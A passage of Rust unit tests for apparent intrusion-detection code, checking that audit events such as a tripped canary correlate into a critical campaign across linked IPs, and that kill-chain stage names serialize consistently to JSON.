        make_audit(3_000, ip(3), None, Some(CanaryKind::Route), "serve_tarpit", "hard_canary_tripped"),
    ];
    assert_eq!(correlate_audit_records(&events), Vec::new());
    let mapped: IpAddr = "::ffff:198.51.100.2".parse().expect("ip");
    let [campaign] = &correlate_linked_records(&events, &[(ip(1), mapped), (ip(3), ip(77))])[..] else { panic!("one campaign") };
    assert_eq!((campaign.severity.as_str(), &campaign.actor_ips[..]), ("critical", &["198.51.100.1".to_owned(), "198.51.100.2".to_owned()][..]));
}

#[test]
fn a_stage_is_called_the_same_in_text_and_in_json() {
    use KillChainStage::{CredentialHarvest, Exploitation, KernelPostExploit, LateralMovement, Recon};
    for stage in [Recon, Exploitation, CredentialHarvest, LateralMovement, KernelPostExploit] {
        assert_eq!(serde_json::to_value(stage).expect("json"), serde_json::json!(stage.as_str()));
    }
}
